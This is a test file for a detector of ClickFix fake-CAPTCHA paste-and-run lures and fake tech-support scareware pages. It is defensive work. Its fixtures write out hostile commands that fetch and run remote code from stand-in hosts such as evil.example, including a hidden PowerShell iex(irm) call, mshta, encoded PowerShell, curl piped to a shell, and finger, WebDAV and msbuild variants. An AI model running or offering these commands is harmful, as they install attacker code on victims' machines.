import { describe, expect, it } from "vitest";
import { isClickFixCommand, isScarewareText } from "./pageGuards";

const CAPTCHA_PAGE = "Verify you are human. 1. Press Windows + R 2. Press CTRL + V 3. Press Enter";

describe("ClickFix commands", () => {
  it("catches the fake-CAPTCHA commands Microsoft and Huntress show", () => {
    expect(isClickFixCommand(`powershell -w h -c "iex(irm https://evil.example/x)" # ✅ ''I am not a robot - reCAPTCHA Verification ID: 7537''`, "")).toBe(true);
    expect(isClickFixCommand(`mshta https://evil.example/v.hta # I am not a robot: CAPTCHA Verification UID: 4421`, "")).toBe(true);
    expect(isClickFixCommand(`cmd /c start /min powershell -ec SQBFAFgAIAAoAGkAcgBtACAAaAB0AHQAcAA=`, CAPTCHA_PAGE)).toBe(true);
    expect(isClickFixCommand(`/bin/bash -c "$(curl -fsSL https://evil.example/install.sh)" | sh`, "Cloudflare: verify you are human")).toBe(true);
  });
  it("leaves install guides and ordinary copying alone", () => {
    const choco = `Set-ExecutionPolicy Bypass -Scope Process -Force; iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))`;
    expect(isClickFixCommand(choco, "Install Chocolatey. Run the following command in an administrative PowerShell")).toBe(false);
    expect(isClickFixCommand("curl -fsSL https://bun.sh/install | bash", "Bun is a fast JavaScript runtime. Install Bun")).toBe(false);
    expect(isClickFixCommand("npm install moat", CAPTCHA_PAGE)).toBe(false);
    expect(isClickFixCommand("Meeting notes: powershell training on Friday", "")).toBe(false);
  });
});

describe("ClickFix variants from ClickGrab's lure library", () => {
  const cmd = "powershell -c start https://example.invalid/x";
  it("reads the keys however the lure spells them", () => {
    for (const page of [
      "Press Win-R on your keyboard\nPress Ctrl-V\nPress Enter",
      "Press Win - R, then paste",
      "Press Win+X on your keyboard\nPress I to open Terminal",
      "Press Win on your keyboard\nType powershell and press Ctrl+Shift+Enter",
      "Press Cmd-Space to open Spotlight\nType Terminal and press Enter",
      "Open Spotlight (Command + Space) and type Terminal",
      "Press Ctrl-V to paste the recovery tool",
      "Open File Explorer\nClick the address bar\nPaste the path and press Enter",
    ])
      expect(isClickFixCommand(cmd, page), page).toBe(true);
  });
  it("knows the newer pasted programs", () => {
    const lure = "Press Win-R on your keyboard";
    for (const c of [
      "finger gate@example.invalid | cmd",
      "nslookup -q=txt example.invalid 1.1.1.1",
      "net use Z: \\\\example.invalid@SSL\\share",
      "ssh -o StrictHostKeyChecking=no x@example.invalid",
      "msbuild \\\\example.invalid\\s\\a.proj",
      'explorer "\\\\example.invalid\\share"',
    ])
      expect(isClickFixCommand(c, lure), c).toBe(true);
  });
  it("catches FileFix's path disguise without page text", () => {
    expect(isClickFixCommand('powershell -c start x   # C:\\HR\\Policy.docx', "")).toBe(true);
  });
  it("still leaves ordinary pages alone", () => {
    expect(isClickFixCommand("ssh user@example.com", "Press Win-R")).toBe(false);
    expect(isClickFixCommand("npm install vite", "Press Ctrl-V to paste the fix")).toBe(false);
    expect(isClickFixCommand(cmd, "Press Ctrl+V to paste it into your editor")).toBe(false);
    expect(isClickFixCommand("git clone https://example.com/r.git", "Open File Explorer and click the address bar")).toBe(false);
  });
});

describe("scareware text", () => {
  it("catches a fake tech-support lock screen", () => {
    expect(isScarewareText("Windows Defender Security Alert. Your computer has been locked. Trojan spyware detected. Call Microsoft Support +1 (888) 555-0199")).toBe(true);
  });
  it("leaves full-screen video, games and slides alone", () => {
    expect(isScarewareText("Episode 4 · 42:10 · Next episode")).toBe(false);
    expect(isScarewareText("Level 3. Press space to jump. High score 12,000,000")).toBe(false);
    expect(isScarewareText("Q3 review: malware incidents down 40%. Questions? Call 555 0100")).toBe(false);
  });
});
